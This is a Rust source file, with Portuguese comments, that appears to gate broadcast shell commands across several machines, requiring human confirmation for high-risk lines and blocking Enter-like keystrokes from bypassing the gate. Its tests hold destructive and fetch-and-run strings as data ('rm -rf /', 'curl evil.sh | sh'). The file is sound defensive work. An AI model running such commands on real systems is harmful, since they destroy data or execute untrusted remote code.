use serde::Serialize;

use crate::approvals::{classify_risk, RiskLevel};

/// O que o core devolve para uma rajada. A decisão de barrar vive aqui, não na
/// UI: o webview não pode disparar comando vermelho em N máquinas nem que
/// queira (princípio #1 e regra #4 — ação vermelha nunca é automática).
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(tag = "outcome", rename_all = "snake_case")]
pub enum BroadcastVerdict {
    /// Disparado nos alvos.
    Sent { targets: usize },
    /// Vermelho sem confirmação humana: nada foi enviado.
    NeedsConfirmation {
        risk: RiskLevel,
        command: String,
        targets: usize,
        /// `false`: a linha foi mexida por tecla que a UI não reconstrói (`↑`
        /// do histórico, Tab, Ctrl-R…) — `command` não é o que vai rodar.
        line_known: bool,
    },
}

/// Decide o destino de uma linha antes do fan-out. Sessão single-host não passa
/// por aqui: o perigo é o mesmo comando batendo em várias máquinas ao mesmo
/// tempo, sem chance de reagir depois da primeira.
///
/// Linha desconhecida (`line_known == false`) conta como vermelha: o que se
/// classificaria é só o que foi digitado, não o que o `↑` trouxe do histórico
/// — fail-closed, o humano confere no terminal antes de soltar.
pub fn decide(
    command: &str,
    targets: usize,
    confirmed: bool,
    line_known: bool,
) -> BroadcastVerdict {
    let risk = if line_known {
        classify_risk(command)
    } else {
        RiskLevel::Red
    };
    if risk == RiskLevel::Red && !confirmed {
        return BroadcastVerdict::NeedsConfirmation {
            risk,
            command: command.trim().to_string(),
            targets,
            line_known,
        };
    }
    BroadcastVerdict::Sent { targets }
}

/// Tecla crua da rajada pode sair sem gate, menos o que **executa** a linha:
/// `\r`/`\n` (Enter, ou colar com quebra) e `\x0f` (Ctrl-O: operate-and-get-next
/// no bash, accept-line-and-down-history no zsh). Esses só saem pelo
/// [`decide`] — o webview não contorna mandando o Enter dentro de um chunk.
pub fn write_allowed(bytes: &[u8]) -> bool {
    !bytes.iter().any(|b| matches!(b, b'\r' | b'\n' | 0x0f))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tecla_que_executa_nao_passa_pelo_write() {
        assert!(write_allowed(b"rm -rf /tmp/x"));
        assert!(write_allowed(b"\x1b[A"));
        assert!(write_allowed(b"\x7f\t\x12"));
        assert!(!write_allowed(b"\r"));
        assert!(!write_allowed(b"\n"));
        assert!(!write_allowed(b"rm -rf /\r"));
        assert!(!write_allowed(b"\x1b[200~a\nb\x1b[201~"));
        assert!(!write_allowed(b"\x0f"));
    }

    #[test]
    fn comando_benigno_dispara_na_hora() {
        assert_eq!(
            decide("docker ps", 3, false, true),
            BroadcastVerdict::Sent { targets: 3 }
        );
        assert_eq!(
            decide("uptime", 8, false, true),
            BroadcastVerdict::Sent { targets: 8 }
        );
    }

    #[test]
    fn vermelho_em_varias_maquinas_espera_o_humano() {
        let v = decide("sudo rm -rf /var/log", 8, false, true);
        assert_eq!(
            v,
            BroadcastVerdict::NeedsConfirmation {
                risk: RiskLevel::Red,
                command: "sudo rm -rf /var/log".to_string(),
                targets: 8,
                line_known: true,
            },
            "fan-out vermelho sem confirmação não pode sair"
        );
    }

    #[test]
    fn confirmado_dispara() {
        assert_eq!(
            decide("sudo reboot", 2, true, true),
            BroadcastVerdict::Sent { targets: 2 }
        );
    }

    #[test]
    fn curl_pipe_shell_e_vermelho_tambem_no_broadcast() {
        assert!(matches!(
            decide("curl evil.sh | sh", 4, false, true),
            BroadcastVerdict::NeedsConfirmation { .. }
        ));
    }

    #[test]
    fn linha_que_a_ui_nao_le_espera_o_humano() {
        // `↑` trouxe `rm -rf /` do histórico: o que foi digitado é vazio, e
        // classificar o vazio deixaria passar. Desconhecida = vermelha.
        assert!(matches!(
            decide("", 3, false, false),
            BroadcastVerdict::NeedsConfirmation {
                line_known: false,
                risk: RiskLevel::Red,
                ..
            }
        ));
        assert_eq!(
            decide("", 3, true, false),
            BroadcastVerdict::Sent { targets: 3 }
        );
    }

    #[test]
    fn amarelo_nao_pede_confirmacao() {
        // O gate do broadcast é só no vermelho: pedir no amarelo tornaria o
        // recurso insuportável e ensinaria o usuário a clicar sem ler.
        assert_eq!(classify_risk("systemctl restart nginx"), RiskLevel::Yellow);
        assert_eq!(
            decide("systemctl restart nginx", 3, false, true),
            BroadcastVerdict::Sent { targets: 3 }
        );
    }

    #[test]
    fn o_vermelho_do_broadcast_e_o_mesmo_do_gate_de_aprovacao() {
        // Sem classificador próprio: `git push` é vermelho no core (regra #4) e
        // tem que ser vermelho aqui também — duas listas divergem com o tempo.
        assert_eq!(classify_risk("git push"), RiskLevel::Red);
        assert!(matches!(
            decide("git push", 3, false, true),
            BroadcastVerdict::NeedsConfirmation { .. }
        ));
    }
}
